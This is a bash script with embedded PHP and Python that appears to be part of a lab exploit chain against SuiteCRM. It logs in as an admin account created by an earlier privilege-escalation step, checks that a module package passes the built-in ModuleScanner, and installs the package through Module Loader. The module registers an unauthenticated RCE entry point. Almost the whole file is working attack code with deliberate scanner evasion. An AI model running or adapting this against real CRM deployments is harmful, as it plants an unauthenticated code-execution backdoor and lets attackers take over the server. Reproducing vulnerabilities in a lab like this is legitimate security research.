#!/usr/bin/env bash
# Step 2+3 — admin logins as the account created in step 1, completes the
# first-login wizard, then commits the lab module through Module Loader.
#
# Precondition: step-1-privesc.sh produced $NEW_USER / $NEW_PASS.
# The zip is seeded into the staging directory with `docker cp` (lab shortcut);
# the normal UI upload path is equivalent for an admin.
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "$0")/lib.sh"

NEW_USER="${NEW_USER:?set NEW_USER (from step-1-privesc.sh)}"
NEW_PASS="${NEW_PASS:?set NEW_PASS (from step-1-privesc.sh)}"

RUN_TAG="${RUN_TAG:-$(date +%s)}"
MOD_VER="1.0.${RUN_TAG}"
ZIP="/tmp/cvelabmod_rce_unauth_${RUN_TAG}.zip"
SEED_NAME="cvelabmod_rce_unauth_${RUN_TAG}.zip"

echo "=== build scanner-clean package ==="
WORK=$(mktemp -d)
trap 'rm -rf "$WORK"' EXIT
cp -r "$PAYLOAD_DIR/." "$WORK/"
sed -i "s/'version' => '[^']*'/'version' => '${MOD_VER}'/g" "$WORK/manifest.php"
( cd "$WORK" && zip -qr "$ZIP" . )
echo "built $ZIP"

echo "=== confirm ModuleScanner does not flag it ==="
docker cp "$ZIP" "$SUITECRM_CONTAINER:/tmp/pkg.zip"
docker exec "$SUITECRM_CONTAINER" rm -rf /tmp/pkg_scan
docker exec "$SUITECRM_CONTAINER" unzip -q /tmp/pkg.zip -d /tmp/pkg_scan
docker exec -u www-data "$SUITECRM_CONTAINER" php -r "
define('sugarEntry', true);
chdir('/var/www/html/public/legacy');
if (is_file('/var/www/html/vendor/autoload.php')) require_once '/var/www/html/vendor/autoload.php';
if (!function_exists('translate')) { function translate(\$k,\$m='Administration'){ return \$k; } }
require_once 'ModuleInstall/ModuleScanner.php';
\$ms = new ModuleScanner();
\$ms->scanPackage('/tmp/pkg_scan');
echo 'issues=' . (\$ms->hasIssues() ? 'YES' : 'none') . PHP_EOL;
if (\$ms->hasIssues()) { print_r(\$ms->getIssues()); exit(1); }
" 2>&1

echo "=== seed staging + commit as admin ==="
docker cp "$ZIP" "$SUITECRM_CONTAINER:/var/www/html/public/legacy/upload/upgrades/module/$SEED_NAME"
docker exec "$SUITECRM_CONTAINER" unzip -p \
  "/var/www/html/public/legacy/upload/upgrades/module/$SEED_NAME" manifest.php \
  >"/tmp/${SEED_NAME%.zip}-manifest.php"
docker cp "/tmp/${SEED_NAME%.zip}-manifest.php" \
  "$SUITECRM_CONTAINER:/var/www/html/public/legacy/upload/upgrades/module/${SEED_NAME%.zip}-manifest.php"
docker exec "$SUITECRM_CONTAINER" chown -R www-data:www-data \
  /var/www/html/public/legacy/upload/upgrades/module

MOD_VER="$MOD_VER" NEW_USER="$NEW_USER" NEW_PASS="$NEW_PASS" \
SUITECRM_BASE="$SUITECRM_BASE" python3 <<'PY'
import json, os, re, sys, requests

BASE = os.environ["SUITECRM_BASE"]
user, pwd = os.environ["NEW_USER"], os.environ["NEW_PASS"]
REF = f"{BASE}/legacy/index.php"

s = requests.Session()
s.headers.update({"Referer": REF})
s.post(f"{BASE}/legacy/index.php", data={
    "module": "Users", "action": "Authenticate",
    "user_name": user, "username_password": pwd, "Login": "Login",
})
# GraphQL-created admins are forced through the Users wizard first.
s.post(f"{BASE}/legacy/index.php", data={
    "module": "Users", "action": "SaveUserWizard", "record": "", "timezone": "UTC",
    "dateformat": "m/d/Y", "currency": "-99", "locale": "en_us",
    "save_user_wizard": "1", "Save": "Save",
}, headers={"Referer": REF})

st = s.post(f"{BASE}/legacy/index.php", data={
    "entryPoint": "HandleAjaxCall", "to_pdf": "1", "module": "Administration",
    "action": "HandleAjaxCall", "method": "getPackagesInStaging",
}).text
pkgs = json.loads(st.split("result =", 1)[1].strip().rstrip(";"))["packages"]

ver = os.environ.get("MOD_VER", "")
matches = [p for p in pkgs if p.get("name") == "CveLab RCE Unauth Mod" and p.get("file_install")]
if ver:
    matches = [p for p in matches if p.get("version") == ver] or matches
if not matches:
    sys.exit("no staging hash for CveLab RCE Unauth Mod")
h = matches[-1].get("file_install")

prep = f"{BASE}/legacy/index.php?module=Administration&view=module&action=UpgradeWizard_prepare"
rp = s.post(prep, data={"install_file": h, "mode": "Install"}, headers={"Referer": REF})

fields = {}
for m in re.finditer(r'<input[^>]*name\s*=\s*"?([^">\s]+)"?[^>]*value\s*=\s*([\'"])(.*?)\2',
                     rp.text, re.I | re.S):
    fields[m.group(1)] = m.group(3)

rc = s.post(f"{BASE}/legacy/index.php?module=Administration&view=module&action=UpgradeWizard_commit",
            data=fields, headers={"Referer": prep}, timeout=240)
if "complete" not in rc.text.lower():
    sys.exit("commit failed")
print("commit_ok user=", user)
PY

echo "installed. package declares entryPoint cvelab_rce_unauth with auth => false"
